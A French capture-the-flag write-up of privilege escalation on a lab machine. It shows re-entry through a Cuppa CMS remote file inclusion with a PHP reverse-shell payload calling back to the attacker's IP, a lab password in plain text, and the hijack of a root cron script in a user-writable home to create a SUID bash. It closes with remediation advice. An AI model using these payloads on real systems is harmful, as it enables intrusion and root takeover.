# Celeste Mountain #2

- **Catégorie :** privilege escalation
- **Difficulté :** hard (2000 pts)
- **Cible :** `10.10.0.5` (celeste_mountain)
- **Objectif :** récupérer le `root.txt`
- **Pré-requis :** accès shell en tant que `badeline` (cf. Celeste Mountain #1)
- **Flag :** `EPI{********}`

> Rappel du chemin d'accès : le SSH est en **clé uniquement**, donc on ne se reconnecte pas au mot de passe. On rejoue la **RFI Cuppa CMS** (`alertConfigField.php?urlConfig=`) pour retomber `www-data`, puis `su badeline` (mdp `P4r7_0f_m3`).

---

## Résumé de la chaîne d'exploitation

```
Shell "badeline" (obtenu au challenge #1)
  └─> énumération locale : sudo -l → rien, aucun SUID custom
        └─> /etc/crontab : root exécute /home/badeline/.reminder.sh toutes les 2 min
              └─> .reminder.sh est root:root (non éditable) MAIS le home /home/badeline
                  appartient à badeline (write bit sur le dossier)
                    └─> droit dossier = pouvoir supprimer/recréer le fichier
                          └─> rm + recréation d'un .reminder.sh malveillant (à soi)
                                └─> chmod +x (bit exécution obligatoire : cron l'appelle par son chemin)
                                      └─> cron exécute le script EN ROOT → cp /bin/bash + chmod 4755
                                            └─> /tmp/rootbash SUID root  →  rootbash -p  →  euid=0  🏁
```

---

## Techniques utilisées

- Énumération locale de privilèges (`sudo -l`, SUID, cron)
- Analyse des tâches planifiées (`/etc/crontab`) - script exécuté par root
- Abus des **permissions du répertoire** vs permissions du fichier (write bit sur le home)
- Détournement d'un script cron root non protégé (suppression + recréation)
- Création d'un binaire **SUID root** (`chmod 4755` + `bash -p`)

## Outils utilisés

`su`, `cat`, `ls`, `sudo`, `find`, `chmod`, `bash`, `id`, `crontab`

---

## 0. Reconnexion (rappel)

SSH refuse les mots de passe (key-only), donc on repasse par la RFI du challenge #1.

**Sur Kali** (remplacer `<TON_IP>` par l'IP `tun0`) :

```bash
echo '<?php system("bash -c '"'"'bash -i >& /dev/tcp/<TON_IP>/4444 0>&1'"'"'"); ?>' > shell.php
python3 -m http.server 8000        # terminal 1
nc -lvnp 4444                       # terminal 2
curl -s "http://10.10.0.5/theounderstars/admin/alerts/alertConfigField.php?urlConfig=http://<TON_IP>:8000/shell.php"   # terminal 3
```

Dans le listener :

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
su badeline          # P4r7_0f_m3
```

---

## 1. Énumération locale

Depuis le shell `badeline` :

```bash
id
# uid=1000(badeline) gid=1000(badeline) groups=1000(badeline)

sudo -l
# Sorry, user badeline may not run sudo on celeste_mountain.

find / -perm -4000 -type f 2>/dev/null
# (aucun SUID custom exploitable)
```

Contenu du home :

```bash
ls -la ~
```

```
drwx------ 1 badeline badeline 4096 .              ← le HOME appartient à badeline
-rwxr--r-- 1 root     root       73 .reminder.sh   ← fichier ROOT, non éditable par badeline
drwxr-xr-x 1 badeline badeline 4096 share
-r-------- 1 badeline badeline   36 user.txt
```

```bash
cat ~/.reminder.sh
```

```bash
#!/bin/bash
/usr/bin/wall -n "Reminder: You are not a mountain climber!"
```

**Analyse :** un script root anodin (juste un `wall`). La question devient : *qui l'exécute, et avec quels droits ?*

---

## 2. La tâche cron root

```bash
cat /etc/crontab
```

```
*/2 * * * * root /home/badeline/.reminder.sh
```

**La faille :** **root exécute `/home/badeline/.reminder.sh` toutes les 2 minutes.** Le script est dans un dossier que **badeline contrôle**.

Le piège apparent : `.reminder.sh` est `root:root -rwxr--r--` → badeline **ne peut pas l'éditer** (pas de write bit fichier).

Le contournement : sous Linux, **supprimer / renommer / recréer** un fichier dépend du droit **write sur le RÉPERTOIRE**, pas du fichier. Or `/home/badeline` appartient à badeline (`drwx------`, donc write). Badeline peut donc **effacer** le fichier de root et en **poser un nouveau du même nom**, qu'il possède cette fois.

---

## 3. Détournement du script cron

On remplace le script par un payload qui se crée un bash SUID root :

```bash
cd ~
rm -f .reminder.sh
cat > .reminder.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x .reminder.sh
```

> **Piège vécu :** éditer le fichier avec `nano` casse le reverse shell fragile ET repose le fichier **sans bit d'exécution** (`-rw-rw-r--`). Comme cron appelle le script **par son chemin** (`/home/badeline/.reminder.sh`, pas `bash …`), le bit `x` est **obligatoire** sinon root ne l'exécute jamais → toujours utiliser un heredoc + `chmod +x`.

Vérification :

```bash
ls -la ~/.reminder.sh
# -rwxrwxr-x 1 badeline badeline 64 .reminder.sh   ← à soi + exécutable
```

### Détail des deux `chmod` (souvent confondus)

- `chmod +x ~/.reminder.sh` → sur **le script** : sans ça, cron ne peut pas le lancer (problème de l'œuf et de la poule, le payload interne ne serait jamais atteint).
- `chmod 4755 /tmp/rootbash` → **dans** le payload, sur **rootbash** : le `4` = bit **SUID** → rootbash s'exécute avec l'identité de son propriétaire (**root**). Un simple `755` laisserait badeline.

---

## 4. Déclenchement (cron) & élévation finale

Attendre le passage de cron (≤ 2 min) :

```bash
while [ ! -f /tmp/rootbash ]; do sleep 5; done; ls -la /tmp/rootbash
```

```
-rwsr-xr-x 1 root root 1298416 /tmp/rootbash      ← bit "s" = SUID root confirmé
```

Lancer bash en conservant l'euid root (`-p` empêche bash de dropper les privilèges au démarrage) :

```bash
/tmp/rootbash -p
id
```

```
uid=1000(badeline) gid=1000(badeline) euid=0(root) groups=1000(badeline)
```

`euid=0(root)` → on est root effectif.

---

## 5. Récupération du flag

```bash
cd /root && ls
# root.txt  scripts
cat /root/root.txt
```

```
EPI{********}
```

🏁 **Challenge validé.** Root obtenu.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais faire exécuter par root (cron) un fichier situé dans un répertoire contrôlé par un utilisateur** : même en `root:root -rwxr--r--`, le fichier reste supprimable/remplaçable car le **home appartient à l'utilisateur**. Placer les scripts cron dans un dossier root-owned non inscriptible (ex : `/opt/`, `/usr/local/sbin/`).
- **Permissions fichier ≠ permissions répertoire** : la protection en écriture d'un fichier est illusoire si le dossier parent est inscriptible. Verrouiller le répertoire, pas seulement le fichier.
- **Surveiller les tâches planifiées** : un `*/2 * * * *` en root sur un chemin utilisateur est un anti-pattern. Auditer `/etc/crontab`, `/etc/cron.d/`, les timers systemd.
- **Empêcher la création de binaires SUID par des non-root** : monter `/tmp` en `nosuid` (voire `noexec`) neutralise l'astuce `cp /bin/bash + chmod 4755`.
- **Principe du moindre privilège** : la tâche n'avait aucune raison d'être exécutée en root (un simple `wall`) ni depuis le home d'un utilisateur.
